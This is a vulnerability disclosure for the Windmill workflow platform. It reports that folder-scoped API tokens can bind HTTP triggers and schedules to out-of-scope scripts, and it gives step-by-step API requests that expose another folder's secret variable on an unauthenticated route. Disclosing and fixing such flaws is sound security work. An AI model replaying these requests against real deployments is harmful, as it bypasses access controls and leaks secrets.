https://github.com/windmill-labs/windmill/

## Finding 1: Path-scoped tokens can bind and publish out-of-scope scripts and flows through HTTP triggers and schedules

## Disclosure

 - 23 Nov 2026 - reported via https://github.com/windmill-labs/windmill/security/advisories/GHSA-mr6r-26f3-8f25
 - 25 Nov 2026 - closed, no reason given
 - 1 Dec 2026 - disclosed

### Version
<= 1.882.0

### CWE
CWE-863: Incorrect Authorization

### CVSS
6.5 (CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:N/A:N)

## Summary

API tokens can be limited to a path with scopes such as `http_triggers:write:f/fa/*` or `schedules:write:f/fa/*`. The trigger and schedule create handlers check the token scope against the path of the trigger or schedule being created. They never check the target `script_path` (script or flow) that the trigger or schedule will run. A token restricted to one folder's triggers can therefore bind a trigger to any script or flow in the workspace that the token owner can run, and publish it on a route. The same token is refused when it reads the variable, runs the script directly, or creates a trigger outside its folder.

## Details

`create_schedule` and the generic trigger create handler call `check_scopes` for `{domain}:write:{trigger path}`. After that, `script_path` only goes through `normalize_script_path` and `check_new_hub_paths`, which validates hub paths only. The job runs as the token owner, so a runnable the owner cannot access is refused at run time (a fresh user with no access to the target folder got 401 "You are not authorized to access this script" on the route, and 404 "script not found" when creating the schedule). The issue is a scope bypass: a token that was deliberately restricted to one folder's triggers and schedules gets the owner's full runnable reach, with attacker-chosen arguments for schedules, and can expose results on an unauthenticated route. It does not give access beyond what the owner could do with an unscoped token.

The repository's maintainers treat path-scope gaps as bugs (GHSA-2ppx-66jv-wpw5 for `scripts/list_search`, and open PRs for path-scope enforcement on script read routes).

## Proof of Concept

Lab: Windmill CE v1.882.0-9-g1fb70c4fa, docker compose (postgres:16, server, worker), server on 127.0.0.1:30801. Default superadmin admin@windmill.dev / changeme. Workspace `ws1`, folders `fa` and `fb`, non-admin user `bob@example.com` (developer) added as owner of both folders.

1. Setup as admin. Create secret variable `f/fb/sec` = `SECRET-VALUE-FB`, script `f/fb/priv` returning `'SECRET-CODE-FB'`, flow `f/fb/flow` returning 2, and script `f/fb/dump`:

```ts
import * as wmill from "windmill-client";
export async function main(){ return await wmill.getVariable("f/fb/sec") }
```

2. As bob, mint a token limited to folder fa:

```
POST /api/users/tokens/create
{"label":"bob-ci2","scopes":["http_triggers:write:f/fa/*","http_triggers:read:f/fa/*"]}
```

3. Control, same scoped token, direct access (all refused):

```
GET  /api/w/ws1/variables/get_value/f/fb/sec      -> Permission denied: Access denied. Required scope: variables:read
POST /api/w/ws1/jobs/run/p/f/fb/dump              -> Permission denied: Access denied. Required scope: jobs:run:scripts
POST /api/w/ws1/http_triggers/create path f/fb/h3 -> Permission denied: Required scope: http_triggers:write:f/fb/h3
```

Bob's unscoped token reads the variable (`"SECRET-VALUE-FB"`), so the token scope is the only thing withholding it.

4. Exploit, same scoped token:

```
POST /api/w/ws1/http_triggers/create
{"path":"f/fa/h2","script_path":"f/fb/dump","is_flow":false,"route_path":"leak2","request_type":"sync",
 "authentication_method":"none","http_method":"get","is_static_website":false,
 "workspaced_route":true,"wrap_body":false,"raw_string":false,"mode":"enabled"}
-> f/fa/h2
```

5. Unauthenticated request (no Authorization header):

```
GET /api/r/ws1/leak2
-> "SECRET-VALUE-FB"
```

The first call after creation can return `Trigger not found` or a transient worker error while the route cache and script lock settle; the repeated call returns the secret.

6. Same with a flow target (`is_flow:true`, `script_path:"f/fb/flow"`, route `leak4`): unauthenticated `GET /api/r/ws1/leak4` returned `2`.

7. Schedule variant, bob token with only `schedules:write:f/fa/*`:

```
POST /api/w/ws1/schedules/create
{"path":"f/fa/bobs","schedule":"0 * * * * *","timezone":"UTC","script_path":"f/fb/dump","is_flow":false,"args":{},"enabled":true}
-> f/fa/bobs
```

Within a minute the job list (as admin) shows a run of `f/fb/dump` with `schedule_path f/fa/bobs`, `permissioned_as u/bob`. The same variant with an admin-owned token ran `f/fb/priv` as `u/admin`.

8. Owner-access check (second run, fresh objects): a new non-admin user `carl` who owns only folder `fc`, with a scoped token `http_triggers:write:f/fc/*`, created triggers at `f/fc/x` and `f/fc/y` pointing at an admin-owned script in folder `fd` that carl cannot read. Creation returned 201, but the unauthenticated GET of the route returned 401 "You are not authorized to access this script: f/fd/dump2", and the schedule create returned 404. A new scoped token for bob reproduced steps 3 to 5 with fresh triggers.

| Route | Token scope | Result |
|---|---|---|
| POST /http_triggers/create, script_path f/fb/dump | http_triggers:write:f/fa/* | created; unauthenticated GET returns the f/fb secret variable |
| POST /http_triggers/create, flow f/fb/flow | http_triggers:write:f/fa/* | created; unauthenticated GET returns the flow result |
| POST /schedules/create, script_path f/fb/dump or f/fb/priv | schedules:write:f/fa/* | runs the out-of-scope script as the token owner every minute with attacker args |
| POST /jobs/run/p/f/fb/dump (control) | http_triggers:write:f/fa/* | 403 |
| GET /variables/get_value/f/fb/sec (control) | http_triggers:write:f/fa/* | 403 |
| POST /http_triggers/create at path f/fb/h3 (control) | http_triggers:write:f/fa/* | 403 |

Not tested: other trigger kinds (websocket, kafka, nats, mqtt, sqs, gcp, postgres, email) that share the generic handler, the edit paths, and flow `on_failure` and handler fields of schedules.

## Impact

A leaked or over-delegated token that was deliberately restricted to one folder's triggers or schedules (for example a CI token for deploying triggers under `f/fa/`) can run any script or flow that its owner can run, with attacker-chosen arguments, and can expose the result on an unauthenticated URL. Where a workspace script reads secrets or returns sensitive data, the scope boundary around folders, variables and resources is bypassed: the lab returned a secret variable in another folder to an anonymous caller. The attacker needs the token only, and the token owner must have access to the target runnable, so this does not exceed what the owner could do unscoped. `docs/auth-surface.md` notes that write scopes on triggers and schedules are powerful, so maintainers may regard some of this as expected; path-restricted scopes would be pointless if the target were unrestricted.

## Suggested Fix (not independently implemented or tested)

In `create_schedule`, `edit_schedule` and the generic trigger create and edit handlers, require `jobs:run:scripts:<script_path>` (or `jobs:run:flows:<script_path>` for flows) through `check_scopes`, and the same for any `on_failure`, `on_success` or `on_recovery` handler paths, before storing the trigger or schedule.
